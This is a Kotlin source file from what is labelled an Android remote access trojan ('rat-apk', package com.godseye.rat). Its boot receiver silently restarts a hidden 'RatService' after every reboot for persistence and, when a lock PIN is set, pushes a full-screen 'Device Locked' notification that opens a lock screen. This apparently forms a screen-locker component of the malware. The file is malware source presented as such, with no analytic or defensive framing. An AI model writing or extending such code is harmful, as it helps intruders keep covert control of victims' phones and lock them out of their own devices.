// language: Kotlin, file: BootReceiver.kt, target: Android (rat-apk)
package com.godseye.rat

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build

class BootReceiver : BroadcastReceiver() {

    override fun onReceive(context: Context, intent: Intent?) {
        if (intent?.action != Intent.ACTION_BOOT_COMPLETED) return
        Config.load(context)
        val svc = Intent(context, RatService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            context.startForegroundService(svc)
        } else {
            context.startService(svc)
        }
        if (Config.lockPin.isNotBlank()) {
            showLockNotification(context)
        }
    }

    private fun showLockNotification(ctx: Context) {
        val chId = "ge_lock"
        val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(chId, "Lock", NotificationManager.IMPORTANCE_HIGH)
            ch.lockscreenVisibility = Notification.VISIBILITY_PUBLIC
            nm.createNotificationChannel(ch)
        }
        val i = Intent(ctx, LockActivity::class.java).apply {
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
        }
        val pi = PendingIntent.getActivity(
            ctx, 77, i,
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )
        val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            Notification.Builder(ctx, chId)
        else
            @Suppress("DEPRECATION") Notification.Builder(ctx)

        val n = builder
            .setSmallIcon(android.R.drawable.ic_lock_lock)
            .setContentTitle("Device Locked")
            .setContentText("Tap to unlock")
            .setFullScreenIntent(pi, true)
            .setAutoCancel(true)
            .build()
        nm.notify(0x6c6f, n)
    }
}